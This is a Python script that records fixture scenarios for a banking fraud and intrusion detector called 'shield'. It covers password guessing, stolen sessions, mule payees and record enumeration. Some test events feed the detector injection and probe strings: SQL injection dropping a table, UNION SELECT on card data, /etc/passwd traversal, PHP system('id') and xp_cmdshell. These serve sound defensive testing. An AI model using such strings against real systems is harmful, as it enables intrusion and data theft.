"""Records what Python's `laya.shield` does, for laya-ts to replay. No model, no network, no torch.

    python laya-ts/scripts/shield_fixtures.py                     # write laya-ts/fixtures/shield.json
    python laya-ts/scripts/shield_fixtures.py --check             # has Python moved since?
    python laya-ts/scripts/shield_fixtures.py --load-state FILE   # does a laya-ts state file load in Python?

Needs Python 3.12 or later: the shield adds amounts with `sum`, which 3.12 rounds differently from 3.11.

The clock is always given, the key is fixed (`KEY`), and check ids are never compared: a later step names a
check by the index of the step that made it.

Format of the document
    key          hex of the HMAC key every scenario runs under
    scenarios    [{name, traps, max_accounts, ask_new_device, steps}]
    ids          [[kind, value, fingerprint]]                       Shield._id
    holes        [[text, bool]]                                     is `looks_for_holes` the answer?
    records      [[resource, number]]                               the longest run of digits
    nets         [[ip, neighbourhood]]
    from_json    [{json, event}] or [{json, error}]                 event_from_json of the decoded text

Steps (an `event` leaves out the fields at their default; a non-finite amount is "nan", "inf" or "-inf")
    check        {event, now, out: [verdict, reasons, score, use_old_contact]} or {event, now, error}
    bulk         `count` checks, i from 0: now = start + i * step; "{i}", "{n}" (i + offset) and "{m}" (i % mod)
                 are replaced in the event's texts. confirm: true confirms every require_approval answer
                 `after` seconds later. out: run-length [[n, verdict, reasons, score, use_old_contact]];
                 confirmed: how many of those confirms answered true
    confirm      {ref (step index; with `index` inside a bulk) | id, now, out}
    report       {ref [, index] | id | event, label, now, out} or {..., error}
    forget       the check ids are dropped (`checks.clear()`)
    save         {length, sha256 [, state]}: the state file's text; `state` only when it is short
                 {numeric: true, state}: compare as JSON values (2 equals 2.0): a state that holds integers
    restart      a new shield (with `traps`, `max_accounts`, `ask_new_device` of this step) loads the state of
                 the latest save
    load         {state}: a new shield loads this text with the scenario's key
"""

from __future__ import annotations

import argparse
import dataclasses
import hashlib
import json
import math
import os
import random
import sys
import tempfile

REPO = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
FIXTURE = os.path.join(REPO, "laya-ts", "fixtures", "shield.json")
if REPO not in sys.path:
    sys.path.insert(0, REPO)

from laya import shield as _shield  # noqa: E402
from laya.shield import ACTIONS, DAY, HOUR, MINUTE, Event, Shield, event_from_json  # noqa: E402

KEY = bytes(range(32))
T = 1_800_000_000.0
STATE_INLINE = 6000

REASONS = frozenset(
    "touched_a_trap looks_for_holes session_was_stopped source_was_stopped tries_many_accounts "
    "too_many_wrong_passwords new_device right_after_many_wrong_passwords many_strange_logins_right_now "
    "tried_other_accounts_before source_was_reported one_device_many_accounts not_their_record "
    "guesses_record_numbers opens_records_of_others opens_far_too_many_records opens_too_many_records "
    "session_used_from_another_device account_was_reported contact_changed_lately password_changed_lately "
    "session_in_two_places faster_than_a_person payee_was_reported new_payee changes_how_to_get_in "
    "much_higher_limit collects_from_many_accounts far_more_than_usual more_than_usual large_first_payment "
    "empties_the_account many_new_payees limit_raised_then_used".split()
)


def _number(value):
    if value is not None and not math.isfinite(value):
        return "nan" if math.isnan(value) else ("inf" if value > 0 else "-inf")
    return value


def _event_json(event):
    out = {}
    for f in dataclasses.fields(Event):
        value = getattr(event, f.name)
        if value != f.default:
            out[f.name] = _number(value) if f.name in ("amount", "balance") else value
    return out


def _fill(event, i, offset, mod):
    def text(v):
        if not isinstance(v, str):
            return v
        return v.replace("{i}", str(i)).replace("{n}", str(i + offset)).replace("{m}", str(i % mod))

    return Event(**{f.name: text(getattr(event, f.name)) for f in dataclasses.fields(Event)})


class Run:
    """One scenario: drives a real Shield and writes down every call."""

    seen = set()

    def __init__(self, name, folder, traps=(), max_accounts=200_000, ask_new_device=True):
        self.path = os.path.join(folder, "state.json")
        self.options = {"traps": list(traps), "max_accounts": max_accounts, "ask_new_device": ask_new_device}
        self.doc = {"name": name, **self.options, "steps": []}
        self.shield = self._new(self.options)
        self.ids = {}
        self.saved = None

    def _new(self, options, path=None):
        f = Shield(
            traps=options["traps"],
            state_path=path,
            max_accounts=options["max_accounts"],
            ask_new_device=options["ask_new_device"],
        )
        if path is None:
            f._key = KEY
        return f

    def _add(self, step):
        self.doc["steps"].append(step)
        return len(self.doc["steps"]) - 1

    def check(self, now, action="other", **fields):
        for name in ("amount", "balance"):
            if fields.get(name) is not None:
                fields[name] = float(fields[name])
        event = Event(action, **fields)
        step = {"op": "check", "event": _event_json(event), "now": float(now)}
        try:
            a = self.shield.check(event, now=float(now))
        except ValueError as e:
            step["error"] = str(e)
            self._add(step)
            return None
        self.seen.update(a.reasons)
        step["out"] = [a.verdict, a.reasons, a.score, a.use_old_contact]
        a.ref = self._add(step)
        self.ids[a.ref] = a.check_id
        return a

    def bulk(self, count, start, step, action="other", offset=0, mod=1, confirm=False, after=9.0, **fields):
        for name in ("amount", "balance"):
            if fields.get(name) is not None:
                fields[name] = float(fields[name])
        template = Event(action, **fields)
        runs, ids, confirmed = [], [], 0
        for i in range(count):
            now = float(start + i * step)
            a = self.shield.check(_fill(template, i, offset, mod), now=now)
            self.seen.update(a.reasons)
            ids.append(a.check_id)
            out = [a.verdict, a.reasons, a.score, a.use_old_contact]
            if runs and runs[-1][1:] == out:
                runs[-1][0] += 1
            else:
                runs.append([1] + out)
            if confirm and a.verdict == "require_approval":
                confirmed += self.shield.confirm(a.check_id, now=now + after)
        ref = self._add(
            {
                "op": "bulk",
                "count": count,
                "start": float(start),
                "step": float(step),
                "offset": offset,
                "mod": mod,
                "confirm": confirm,
                "after": after,
                "event": _event_json(template),
                "out": runs,
                "confirmed": confirmed,
            }
        )
        self.ids[ref] = ids
        return ref

    def _target(self, step, target, index):
        if isinstance(target, Event):
            step["event"] = _event_json(target)
            return target
        if isinstance(target, str):
            step["id"] = target
            return target
        ref = target if isinstance(target, int) else target.ref
        step["ref"] = ref
        if index is None:
            return self.ids[ref]
        step["index"] = index
        return self.ids[ref][index]

    def confirm(self, target, now, index=None):
        step = {"op": "confirm", "now": float(now)}
        check_id = self._target(step, target, index)
        step["out"] = self.shield.confirm(check_id, now=float(now))
        self._add(step)
        return step["out"]

    def report(self, target, label, now, index=None):
        step = {"op": "report", "label": label, "now": float(now)}
        check = self._target(step, target, index)
        try:
            step["out"] = self.shield.report(check, label, now=float(now))
        except ValueError as e:
            step["error"] = str(e)
        self._add(step)

    def forget(self):
        self.shield.checks.clear()
        self._add({"op": "forget"})

    def save(self, numeric=False):
        self.shield.save(self.path)
        with open(self.path, newline="") as f:
            text = f.read()
        self.saved = text
        if numeric:
            step = {"op": "save", "numeric": True, "state": text}
        else:
            step = {"op": "save", "length": len(text), "sha256": hashlib.sha256(text.encode("ascii")).hexdigest()}
            if len(text) <= STATE_INLINE:
                step["state"] = text
        self._add(step)

    def restart(self, **options):
        self.save()
        self.options = {**self.options, **options}
        self.shield = self._new(self.options, self.path)
        self.ids = {}
        self._add({"op": "restart", **self.options})

    def load(self, text):
        with open(self.path, "w", newline="") as f:
            f.write(text)
        with open(self.path + ".key", "w") as f:
            f.write(KEY.hex())
        self.shield = self._new(self.options, self.path)
        self.ids = {}
        self._add({"op": "load", "state": text})


def life(r, account="maya", device="d-maya", ip="203.0.113.7", days=20, payee="City Power", amount=60.0, at_end=T):
    """Three weeks of an ordinary customer, as test_shield.py tells them."""
    for d in range(days, 0, -1):
        at = at_end - d * DAY
        r.check(at, "login", account=account, device=device, ip=ip, ok=True)
        a = r.check(
            at + 40, "payment", account=account, session=f"{account}{d}", device=device, ip=ip, to=payee, amount=amount
        )
        if a.verdict != "allow_now":
            r.confirm(a, at + 60)


# ---------------------------------------------------------------------------------------------- stories


def ordinary_life(r):
    life(r)
    me = dict(account="maya", device="d-maya", ip="203.0.113.7")
    r.check(T, "login", ok=True, **me)
    r.check(T + 60, "payment", session="s", to="City Power", amount=70, **me)
    r.check(T + 90, "payment", session="s", to="Corner Cafe", amount=12, **me)
    r.check(T + 120, "other", text="GET /home", **me)
    r.save()


def password_guessing(r):
    life(r)
    for i in range(12):
        r.check(T + i, "login", account="maya", device="x", ip="198.51.100.4", ok=False)
    r.check(T + 13, "login", account="maya", device="x", ip="198.51.100.4", ok=True)
    r.check(T + 60, "login", account="maya", device="d-maya", ip="203.0.113.7", ok=True)
    # The source is free again an hour after it was stopped.
    r.check(T + HOUR + 11, "login", account="maya", device="x", ip="198.51.100.4", ok=True)
    r.restart()
    r.check(T + HOUR + 20, "login", account="maya", device="d-maya", ip="203.0.113.7", ok=True)


def one_try_each(r):
    life(r)
    r.bulk(120, T, 4, "login", mod=200, account="c{i}", device="x{i}", ip="198.51.{m}.9", ok=False)
    r.check(T + 500, "login", account="maya", device="x999", ip="192.0.2.8", ok=True)
    r.check(T + 500, "login", account="maya", device="d-maya", ip="203.0.113.7", ok=True)
    r.check(T + 501, "change_password", account="maya", device="x999", ip="192.0.2.8", ok=True)
    r.check(T + 502, "change_contact", account="maya", device="x999", ip="192.0.2.8")
    r.check(T + 503, "change_contact", account="maya", device="d-maya", ip="203.0.113.7")
    r.save()
    r.check(T + 2 * HOUR, "login", account="maya", device="x1000", ip="192.0.2.9", ok=True)
    r.save()
    r.check(T + 3 * DAY, "login", account="maya", device="x1001", ip="192.0.2.10", ok=True)
    r.save()


def stolen_login_that_waits(r):
    life(r)
    r.check(T, "login", account="maya", device="x", ip="198.51.100.4", ok=True)
    a = r.check(T + 90, "change_contact", account="maya", session="s1", device="x", ip="198.51.100.4")
    r.confirm(a, T + 95)
    r.check(
        T + 2.5 * DAY,
        "payment",
        account="maya",
        session="s2",
        device="y",
        ip="198.51.100.4",
        to="8820 1145 60",
        amount=4000,
        balance=4100,
    )
    r.save()


def walking_through_records(r):
    life(r)
    for i in range(80):
        r.check(
            T + 90 * i, "read", account="maya", session="s", device="d-maya", ok=True, resource=f"account {4000 + 7 * i}"
        )
    for y in range(2019, 2026):
        for m in range(1, 13):
            r.check(T + y + m, "read", account="ben", session="b", ok=True, resource=f"st-22116541-{y}-{m}")
    r.check(T, "read", account="maya", session="s", ok=True, resource="account 1", owner="someone else")
    r.check(T, "read", account="maya", session="s", ok=True, resource="account 1", owner="maya")
    r.check(T, "read", account="maya", role="staff", session="s", ok=True, resource="account 1", owner="someone else")
    r.check(T, "read", session="s", ok=True, resource="account 12345")
    r.check(T, "read", account="maya", session="s", ok=True, resource="page 12")
    r.save()


def many_paying_one_collector(r):
    for i in range(6):
        life(r, account=f"c{i}", device=f"d{i}")
        a = r.check(
            T + i * HOUR,
            "payment",
            account=f"c{i}",
            session=f"z{i}",
            device=f"d{i}",
            to="mule 77 1188 20",
            amount=900,
            balance=1000,
        )
        if a.verdict == "require_approval":
            r.confirm(a, T + i * HOUR + 9)
    a = r.check(T + DAY, "payment", account="c0", session="z9", device="d0", to="mule 77 1188 20", amount=1)
    r.report(a, "attack", T + DAY)
    for i in range(1, 6):
        r.check(
            T + 2 * DAY, "payment", account=f"c{i}", session=f"y{i}", device=f"d{i}", to="MULE-771188 20", amount=5
        )
    r.check(T + 2 * DAY, "add_payee", account="c1", device="d1", to="mule771188 20")
    r.save()


def raised_limit(r):
    life(r, account="ops7", device="desk7", amount=500)
    r.check(T + 60, "change_limit", account="ops7", role="staff", session="s", device="desk7", amount=9e7)
    r.check(
        T + DAY, "payment", account="ops7", role="staff", session="s", device="desk7", to="5501 9288 31", amount=5e7
    )
    r.check(T + DAY + 1, "payment", account="ops7", session="s", device="desk7", to="5501 9288 31", amount=900)
    r.save()


def traps_and_holes(r):
    r.check(T, "other", ip="198.51.100.4", device="x", text="GET /internal/export-all?x=1")
    r.check(T + 9, "login", account="a", ip="198.51.100.4", device="x", ok=True)
    for text in (
        "q=' OR 1=1; DROP TABLE accounts;--",
        "file=../../../../etc/passwd",
        "id=1 UNION SELECT card FROM cards",
        "note=Rent for O'Neil and sons; thanks",
    ):
        r.check(T, "other", ip="192.0.2.1", device="h", session="sh", text=text)
    r.check(T, "other", ip="192.0.2.2", text="note=Rent for O'Neil and sons; thanks")
    # Stopped for a day, to the second.
    r.check(T + DAY - 1, "other", ip="198.51.100.4")
    r.check(T + DAY, "other", ip="198.51.100.4")
    # Equal to the resource, the payee or the account; inside the text only from six characters on.
    r.check(T, "read", account="b", resource="4400999001")
    r.check(T, "payment", account="c", to="4400999001")
    r.check(T, "login", account="9999", ok=True)
    r.check(T, "other", text="look at 9999")
    r.check(T, "other", text="look at /old-admin please")
    r.check(T, "other", text="GET /INTERNAL/EXPORT-ALL")
    r.check(T, "other", resource="/internal/export-all/x")
    r.check(T, "other", text="\U0001d7cf\U0001d7d0\U0001d7d1 only")
    r.check(T, "other", session="t", text="/old-admin")
    r.check(T + 1, "read", account="d", session="t")
    r.save()


def holes_three_times(r):
    for i in range(3):
        r.check(T + i * MINUTE, "other", ip="192.0.2.50", device="p", text="<?php system('id')")
    r.check(T + 2 * MINUTE + 1, "other", ip="192.0.2.50")
    r.check(T + 2 * MINUTE + HOUR - 1, "other", device="p")
    r.check(T + 2 * MINUTE + HOUR, "other", device="p", ip="192.0.2.50")
    # A known device is not locked out by the address it shares.
    r.check(T - 3 * DAY, "login", account="k", device="kd", ip="192.0.2.60", ok=True)
    for i in range(3):
        r.check(T + 10 * MINUTE + i, "other", ip="192.0.2.60", text="../etc/x")
    r.check(T + 11 * MINUTE, "login", account="k", device="kd", ip="192.0.2.60", ok=True)
    r.check(T + 11 * MINUTE, "login", account="k", device="new", ip="192.0.2.60", ok=True)
    for i in range(25):
        r.check(T + 2 * HOUR + i, "other", ip="192.0.2.70", text="xp_cmdshell")
    r.save()


def a_yes_makes_it_normal(r):
    life(r)
    e = dict(account="maya", session="s", device="new-phone", ip="203.0.113.9")
    r.check(T, "login", ok=True, **e)
    a = r.check(T + 60, "add_payee", to="Landlord 4410", **e)
    r.confirm(a, T + 80)
    r.confirm(a, T + 81)
    r.check(T + 120, "payment", to="Landlord 4410", amount=50, **e)
    r.save()


def survives_a_restart(r):
    life(r)
    r.restart()
    r.check(T, "payment", account="maya", session="s", device="d-maya", to="City Power", amount=70)
    r.check(T, "payment", account="maya", session="q", device="x", to="Someone", amount=70)
    r.save()
    r.restart(max_accounts=1)
    r.check(T + 1, "payment", account="maya", session="q", device="x", to="Someone", amount=70)
    r.save()


def wrong_input(r):
    r.check(T, "steal")
    r.check(T, "")
    r.check(T, "Login", account="a")
    r.report("x", "maybe", T)
    r.report(Event("other"), "Attack", T)
    r.confirm("chk_nope", T)
    r.report("chk_nope", "attack", T)
    r.save()


def two_places(r):
    life(r)
    for i in range(6):
        r.check(
            T + 20 * i,
            "read",
            account="maya",
            session="s",
            device="d-maya",
            ip=("203.0.113.7", "198.51.100.9")[i % 2],
            ok=True,
            resource="/home",
        )
    r.check(T + 130, "add_payee", account="maya", session="s", device="d-maya", ip="198.51.100.9", to="77 8812")
    # IPv6 neighbourhoods, a missing address, and more hops than are kept.
    for i in range(30):
        r.check(
            T + 200 + i,
            "read",
            account="maya",
            session="v6",
            ip=("2001:db8:1:1::1", "2001:db8:1:2::9", "", "2001:db8:2:1::1")[i % 4],
        )
    r.check(T + 260, "change_password", account="maya", session="v6", device="d-maya", ok=True)
    r.check(T + 900, "change_password", account="maya", session="v6", device="d-maya", ok=True)


def copied_session(r):
    life(r)
    r.check(T, "read", account="maya", session="s", device="d-maya", ip="203.0.113.7")
    r.check(T + 1, "read", account="maya", session="s", device="thief", ip="203.0.113.7")
    a = r.check(T + 60, "payment", account="maya", session="s", device="d-maya", to="Somebody", amount=10)
    r.confirm(a, T + 70)
    r.check(T + 80, "payment", account="maya", session="s", device="d-maya", to="Another", amount=10)
    r.check(T + 90, "read", account="ben", session="s")
    r.check(T + 100, "add_payee", account="maya", session="s", device="d-maya", to="Third")
    r.check(T + 70 + 31 * MINUTE, "add_payee", account="maya", session="s", device="d-maya", to="Third")


def guessing_reset_codes(r):
    life(r)
    for i in range(60):
        r.check(
            T + 50 * i,
            "change_password",
            account=f"c{i % 40}",
            ip=f"198.51.{i}.9",
            device=f"q{i}",
            ok=False,
        )
    r.check(T + 3001, "change_password", account="maya", ip="198.51.99.9", device="q99", ok=True)
    r.save()


def late_reports(r):
    pay = lambda who, now: r.check(now, "payment", account=who, device=who, session=who, to="mule", amount=20)  # noqa: E731
    first = pay("ana", T)
    r.forget()
    r.report(first, "attack", T + DAY)
    r.report(Event("payment", account="ana", to="mule"), "attack", T + DAY)
    pay("ben", T + DAY)
    r.report(Event("payment", to="mule"), "safe", T + DAY)
    pay("eva", T + DAY)
    r.report(Event("other", ip="198.51.100.8"), "attack", T + DAY)
    r.check(T + DAY, "login", account="zed", ip="198.51.100.8", ok=True)
    r.check(T + 5 * DAY, "login", account="zed", ip="198.51.100.8", device="z2", ok=True)
    r.check(T + 5 * DAY, "add_payee", account="zed", ip="198.51.100.8", device="z2", to="someone")
    r.check(T + 40 * DAY, "add_payee", account="zed", ip="198.51.100.8", device="z3", to="someone")
    r.report(Event(account="", device="dd", ip="1.2.3.4", session="ss"), "safe", T)
    r.report(Event(account="", device="dd", ip="1.2.3.4", session="ss"), "attack", T)
    r.check(T, "read", session="ss")
    r.save()


def reports_on_a_customer(r):
    life(r)
    theirs = dict(account="maya", device="x", ip="198.51.100.4")
    a = r.check(T, "login", ok=True, **theirs)
    r.report(a, "attack", T + 1)
    r.check(T + 2, "login", ok=True, **theirs)
    r.check(T + 3, "add_payee", to="Gas 1", account="maya", device="d-maya", ip="203.0.113.7")
    r.check(T + 4, "change_contact", session="n", **theirs)
    r.check(T + 8 * DAY, "add_payee", to="Gas 2", account="maya", device="d-maya", ip="203.0.113.7")
    a = r.check(T + 8 * DAY, "payment", to="Gas 3", amount=5, session="m", **theirs)
    r.report(a, "safe", T + 8 * DAY + 5)
    r.report(a, "attack", T + 8 * DAY + 6)
    r.check(T + 8 * DAY + 7, "payment", to="Gas 3", amount=5, **theirs)
    r.save()


def blocked_step(r):
    a = r.check(T, "other", account="ana", device="d", session="s", text="GET /old-admin")
    r.confirm(a, T)
    r.check(T, "read", account="ana", session="s")
    r.report(a, "safe", T)
    r.check(T, "read", account="ana", session="s")


def code_to_the_thiefs_number(r):
    for wait in (0.5, 2.9, 3.5, 20):
        who = f"maya{wait}"
        life(r, account=who)
        thief = dict(account=who, device=f"agent{wait}", ip="198.51.100.9")
        a = r.check(T, "login", ok=True, **thief)
        r.confirm(a, T + 60)
        r.check(T + HOUR, "change_contact", session="x1", **thief)
        at = T + HOUR + wait * DAY
        r.check(at, "login", ok=True, **thief)
        r.check(at + 120, "payment", session="x2", to="mule", amount=4800, balance=4960, **thief)
    r.save()


def confirm_times(r):
    for k, late in enumerate((0, HOUR, HOUR + 0.5, -5 * DAY)):
        who = f"t{k}"
        life(r, account=who)
        a = r.check(T, "login", account=who, device="new", session="s", ok=True)
        r.confirm(a, T + late)
        r.check(T + 1, "login", account=who, device="new", ok=True)
    a = r.check(T, "login", ok=True)
    r.confirm(a, T)
    a = r.check(T, "payment", to="x", amount=3)
    r.confirm(a, T)
    a = r.check(T, "other", device="solo", session="so")
    r.confirm(a, T)
    r.save()


def exact_boundaries(r):
    # A device is known a day after it was first seen, history starts at three days, a change is remembered
    # for three days and the old phone number for thirty.
    for k, later in enumerate((DAY - 0.5, DAY, 3 * DAY - 0.5, 3 * DAY)):
        who = f"b{k}"
        r.check(T, "login", account=who, device="first", ok=True)
        r.check(T + 1, "login", account=who, device="second", ok=True)
        r.check(T + 1 + later, "login", account=who, device="second", ok=True)
        r.check(T + later, "login", account=who, device="third", ok=True)
    for k, later in enumerate((3 * DAY, 3 * DAY + 0.5, 30 * DAY, 30 * DAY + 0.5)):
        who = f"m{k}"
        r.check(T, "login", account=who, device="d", ok=True)
        r.check(T + 1, "change_contact", account=who, device="d")
        r.check(T + 2, "change_password", account=who, device="d")
        r.check(T + 2, "change_limit", account=who, device="d", amount=5)
        r.check(T + 1 + later, "payment", account=who, device="d", to="n", amount=5)
    r.save()


def seven_points_after_a_changed_contact(r):
    # Seven points are blocked outright once the contact was changed; six still get a second step.
    life(r)
    for k, balance in enumerate((70.0, None)):
        at = T + k * DAY
        r.check(at, "change_contact", account="maya", device="d-maya")
        r.check(at + 59, "login", account="maya", device="d-maya", ip="203.0.113.7", ok=True)
        r.check(
            at + 60, "payment", account="maya", session=f"q{k}", device="y", to=f"Someone {k}", amount=60, balance=balance
        )


def one_source_many_accounts(r):
    for i in range(4):
        life(r, account=f"v{i}", device=f"own{i}", days=5)
    shared = dict(device="kiosk", ip="192.0.2.44")
    for i in range(4):
        r.check(T + i, "login", account=f"v{i}", ok=True, **shared)
    r.check(T + 10, "login", account="v0", ok=True, **shared)
    for i in range(6):
        r.check(T + 100 + i, "login", account=f"w{i}", device="probe", ip="192.0.2.45", ok=False)
    r.check(T + 200, "login", account="v1", device="probe", ip="192.0.2.45", ok=True)
    r.check(T + 201, "login", account="v2", device="other", ip="192.0.2.45", ok=True)
    # Ten tries at four accounts from one device; twenty at eight from one address.
    for i in range(14):
        r.check(T + HOUR * 3 + i, "login", account=f"s{i % 4}", device="spray", ok=False)
    for i in range(24):
        r.check(T + HOUR * 6 + i, "login", account=f"s{i % 8}", ip="192.0.2.46", ok=False)
    for i in range(12):
        r.check(T + HOUR * 9 + i, "login", account=f"s{i % 4}", device="both", ip="192.0.2.47", ok=False)
    for i in range(12):
        r.check(T + HOUR * 9 + 20 + i, "login", account=f"s{i % 8}", device=f"one{i}", ip="192.0.2.47", ok=False)
    # A busy office: enough right passwords outweigh the wrong ones.
    for i in range(10):
        r.check(T + HOUR * 12 + i, "login", account=f"o{i}", ip="192.0.2.48", ok=True)
    for i in range(24):
        r.check(T + HOUR * 12 + 30 + i, "login", account=f"o{i % 8}", ip="192.0.2.48", ok=False)
    r.save()


def wrong_passwords_then_right(r):
    life(r)
    for i in range(5):
        r.check(T + i * MINUTE, "login", account="maya", device="y", ok=False)
    r.check(T + 10 * MINUTE, "login", account="maya", device="y", ok=True)
    r.check(T + 11 * MINUTE, "payment", account="maya", device="d-maya", to="New", amount=1)
    r.check(T + 12 * MINUTE, "payment", account="maya", device="y", to="New", amount=1)
    life(r, account="ned", device="d-ned")
    for i in range(12):
        r.check(T + i * HOUR, "login", account="ned", device=f"n{i}", ok=False)
    r.check(T + 13 * HOUR, "login", account="ned", device="n99", ok=True)
    r.check(T + 14 * HOUR, "login", account="ned", device="d-ned", ok=True)
    r.check(T + 14 * HOUR, "login", account="ned", device="d-ned")
    r.bulk(70, T + 20 * HOUR, 1, "login", account="ned", device="z{i}", ok=False)
    r.save()


def no_second_step_for_new_devices(r):
    life(r)
    r.check(T, "login", account="maya", device="x", ip="198.51.100.4", ok=True)
    r.check(T + 60, "payment", account="maya", session="s", device="x", to="Someone", amount=10)


def record_numbers(r):
    for i in range(12):
        r.check(T + i, "read", account="guess", session="g", ok=False, resource=f"acct {1000 + i}")
    r.check(T + 13, "read", account="guess", ok=False, resource="acct 1000")
    r.check(T + 2 * HOUR, "read", account="guess", ok=False, resource="acct 1000")
    for i in range(32):
        r.check(T + i, "read", account="clerk", role="staff", ok=False, resource=f"acct {1000 + i}")


def opening_records(r):
    life(r)
    for i in range(10):
        r.check(T + i, "read", account="maya", session="s", resource=f"r {100 + i}")
    # Every second step doubles what may be opened.
    for i in range(10, 60):
        a = r.check(T + i, "read", account="maya", session="s", resource=f"r {100 + i}")
        if a.verdict == "require_approval":
            r.confirm(a, T + i)
    r.check(T + 2 * HOUR, "read", account="maya", session="s", resource="r 100")
    # The next days: the busiest day so far raises what is normal.
    for day in range(1, 4):
        for i in range(30):
            r.check(T + day * DAY + i, "read", account="maya", resource=f"r {100 + i}")
    # Records that somebody else opened first.
    for i in range(12):
        r.check(T + i, "read", account="first", resource=f"own {7000 + i}")
    for i in range(12):
        r.check(T + 20 + i, "read", account="second", session="x", resource=f"own {7000 + i}")
    r.bulk(400, T + 5 * DAY, 1, "read", offset=20000, account="clerk", role="staff", resource="c {n}")
    r.save()


def amounts(r):
    for who, role in (("u", "customer"), ("b", "business"), ("s", "staff")):
        life(r, account=who, device=f"d-{who}", amount=100)
        me = dict(account=who, role=role, device=f"d-{who}")
        r.check(T, "payment", to="p1", amount=24, balance=10000, **me)
        r.check(T + 1, "payment", to="p2", amount=25, balance=10000, **me)
        r.check(T + 2, "payment", to="p3", amount=200, balance=10000, **me)
        r.check(T + 3, "payment", to="p4", amount=250, balance=0, **me)
        r.check(T + 4, "payment", to="p5", amount=900, balance=1000, **me)
        r.check(T + 5, "payment", to="City Power", amount=300, **me)
        r.check(T + 6, "payment", to="City Power", amount=301, **me)
        r.check(T + 7, "change_limit", amount=1000, **me)
        r.check(T + 8, "change_limit", amount=1001, **me)
    # Small amounts that add up, many new payees in one day, and an old friend that is not yet one.
    life(r, account="slow", device="d-slow", amount=10)
    for i in range(8):
        a = r.check(T + i * HOUR, "payment", account="slow", device="d-slow", to=f"q{i}", amount=9.99)
        if a.verdict == "require_approval":
            r.confirm(a, T + i * HOUR + 1)
    r.check(T + DAY, "payment", account="slow", device="d-slow", to="q0", amount=50)
    r.check(T + DAY, "payment", account="slow", device="d-slow", to="q0", amount=50.01)
    r.check(T + 3 * DAY, "payment", account="slow", device="d-slow", to="q1", amount=20)
    for i in range(10):
        r.check(T + 4 * DAY + i, "payment", account="frac", device="f", to="same", amount=(0.1, 0.2, 0.3, 1e-9)[i % 4])
    r.save()


def collectors(r):
    # Risky payments to one payee by other accounts mark it as a collector, for two weeks.
    for k in range(4):
        who = f"r{k}"
        life(r, account=who, device=f"d-{who}")
        a = r.check(T + k, "payment", account=who, device="borrowed", to="collector", amount=5)
        if k < 2:
            r.confirm(a, T + k + 1)
    life(r, account="late", device="d-late", at_end=T + 14 * DAY + 1)
    r.check(T + 14 * DAY + 1, "payment", account="late", device="d-late", to="collector", amount=5)
    r.check(T + 14 * DAY + 2, "payment", account="late", device="d-late", to="collector", amount=5)
    r.save()


def strange_numbers(r):
    for i, amount in enumerate((float("nan"), float("inf"), -5.0, 0.0, 1e300, 5e-324, 1e16, 123456789.125)):
        r.check(T + i, "payment", account=f"n{i}", device="d", to="x", amount=amount, balance=100)
        r.check(T + i + 0.1, "payment", account=f"n{i}", device="d", to="y", amount=1, balance=float("nan"))
        r.check(T + 4 * DAY + i, "payment", account=f"n{i}", device="d", to="x", amount=amount, balance=-amount)
        r.check(T + 4 * DAY + i, "change_limit", account=f"n{i}", device="d", amount=amount)
    r.save()
    r.restart()
    r.check(T + 5 * DAY, "payment", account="n0", device="d", to="x", amount=1)
    r.check(T + 5 * DAY, "payment", account="n1", device="d", to="x", amount=1)


def odd_names(r):
    names = [
        "Ünïcode \u00df",
        "\u0130STANBUL",
        "\u039f\u0394\u039f\u03a3 \u039f\u03a3",
        "a\u00a0b\u2003c\u001cd-e\u2010f",
        "\U0001d400\U00010400",
        "  - \t- ",
        "tab\there\nnew",
        "\x00nul",
        "\ufeffbom",
    ]
    for i, name in enumerate(names):
        me = dict(account=name, device=name, ip=name[:60], session=name)
        r.check(T + i, "login", ok=True, **me)
        a = r.check(T + i, "payment", to=name, amount=1, **me)
        r.check(T + i, "add_payee", to=name, account="plain", device="p")
        r.report(a, "attack", T + i)
        r.check(T + i, "payment", account="other", to=name.upper(), amount=1)
        r.report(Event("payment", account=name, to=name), "safe", T + i)
    r.check(0.0, "login", account="epoch", device="e", ok=True)
    r.check(10.0, "login", account="epoch", device="e2", ok=True)
    r.check(-5.0, "payment", account="epoch", device="e", session="z", to="t", amount=1)
    r.save()


def caps_of_one_account(r):
    for i in range(25):
        r.check(T + i, "login", account="many", device=f"dev{i}", ok=True)
    r.check(T + 100, "login", account="many", device="dev1", ok=True)
    r.check(T + 101, "login", account="many", device="dev25", ok=True)
    r.save()
    r.bulk(520, T + 1000, 1, "add_payee", account="hoard", device="hd", to="payee {i}", confirm=True)
    r.save()
    r.bulk(70, T + 3000, 1, "payment", account="busy", device="bd", to="one {i}", amount=3, confirm=True)
    r.save()
    r.bulk(505, T + 5000, 1, "payment", account="payer {i}", device="pd{i}", to="popular", amount=3)
    r.save()


def caps_of_records(r):
    r.bulk(5100, T, 0.5, "read", offset=100000, account="bot", role="staff", session="s", resource="rec {n}")
    r.save()
    r.bulk(20, T + 2 * HOUR, 1, "read", offset=100000, account="bot", role="staff", resource="rec {n}")
    r.check(T + 2 * DAY, "read", account="bot", role="staff", resource="rec 999999")
    r.save()


def caps_of_memory(r):
    for i in range(12):
        a = r.check(T + i, "payment", account=f"a{i % 5}", device=f"d{i % 4}", session=f"s{i % 7}", to=f"t{i % 6}", amount=5)
    r.save()
    r.confirm(a, T + 20)
    for i in range(12):
        r.check(T + 30 + i, "read", account=f"a{i % 5}", resource=f"rec {100 + i}")
    r.save()


def caps_of_checks(r):
    big = r.bulk(50001, T, 0.001, "login", ok=True)
    r.confirm(big, T + 60, index=0)
    r.confirm(big, T + 60, index=1)
    r.confirm(big, T + 60, index=50000)
    r.report(big, "attack", T + 60, index=2)


def strange_queue(r):
    r.bulk(2100, T, 0.25, "login", account="c{i}", device="x{i}", ok=False)
    r.save()
    r.check(T + 700, "login", account="c1", device="fresh", ok=True)
    r.bulk(30, T + 30 * DAY, 1, "login", account="c{i}", device="y{i}", ok=False)
    r.check(T + 30 * DAY + 40, "login", account="c1", device="fresh2", ok=True)
    r.save()


INT_STATE = (
    '{"v":2,"accounts":{"%(a)s":[1700000000,{"%(d)s":[1700000000,1700000001,0]},{"%(p)s":[1700000000,1700000000,60,0]},'
    '[[1700000000,60]],[],[],{"contact":1799990000},0,{}]},"payees":{"%(p)s":[{},0]},"sources":{},"usual":[3,0]}\n'
)


def state_from_elsewhere(r):
    ids = {k: r.shield._id(k, v) for k, v in (("account", "maya"), ("device", "d"), ("payee", "friend"))}
    # Python wrote integers where the caller gave it integers, and saves them back as integers.
    r.load(INT_STATE % {"a": ids["account"], "d": ids["device"], "p": ids["payee"]})
